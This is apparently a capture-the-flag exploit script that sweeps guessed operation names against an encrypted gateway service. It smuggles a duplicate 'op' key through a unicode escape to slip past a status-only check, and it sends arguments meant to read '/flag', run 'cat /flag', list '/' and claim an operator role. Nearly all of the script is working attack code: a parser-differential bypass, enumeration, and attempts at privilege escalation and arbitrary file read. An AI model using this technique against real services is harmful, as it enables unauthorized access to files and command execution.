#!/usr/bin/env python3
"""Targeted kitchen-sink-args sweep of more 'read the box' / operator / incident handler names."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["getbox","box_file","boxfile","file_get","fetch","download","download_file","getfile","get_file",
 "retrieve","open_file","openfile","readfile","cat_file","catfile","view_file","viewfile","show_file",
 "showfile","source","src","read_source","box_read_file","readboxfile","boxinfo","box_info","box_status",
 "box_cat","get_flag_file","flag_file","flagfile","readflagfile","get_box_file","box_dump","dump_box",
 "box_export","export_box","fs_read","fs","fs_read_file","read_fs","readfs","ls","dir","listdir","list_dir",
 "glob","find","stat","file_info","fileinfo","file_stat","fstat","read_any","read_arbitrary","arbitrary_read",
 "operator_shell","operator_console","op_console","op_read","oper_read","op_exec","operator_flag",
 "operator_read_file","operator_archive","operator_box","ops_box","ops_read","ops_exec","incident_read",
 "incident_archive","incident_box","incident_file","review_read","review_file","review_box","review_flag",
 "box_ls","box_list","list_box","box_files","files_list","file_list","list_files"]

ARGS = {"path": "/flag", "file": "/flag", "filename": "/flag", "name": "flag", "target": "/flag",
        "node": "tele-a1", "host": "tele-a1", "metric": "flag", "q": "flag", "id": "flag",
        "key": "flag", "cmd": "cat /flag", "command": "cat /flag", "arg": "/flag", "p": "/flag",
        "channel": "oa", "role": "operator", "scope": "operator", "access": "oa", "level": "oa",
        "typ": "operator", "as": "operator", "operator": True, "data": "flag", "text": "flag",
        "dir": "/", "cwd": "/", "root": "/", "prefix": "/", "pattern": "*"}

def call_raw(g, pt_bytes):
    g.seq += 1
    seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:300]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:300]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for name in NAMES:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, str(e)[:80], flush=True); time.sleep(1.5); continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1
            print("HIT", name, "->", st, body[:300], flush=True)
        time.sleep(0.55)
    print("done hits", hits, "of", len(NAMES), flush=True)

if __name__ == '__main__':
    main()
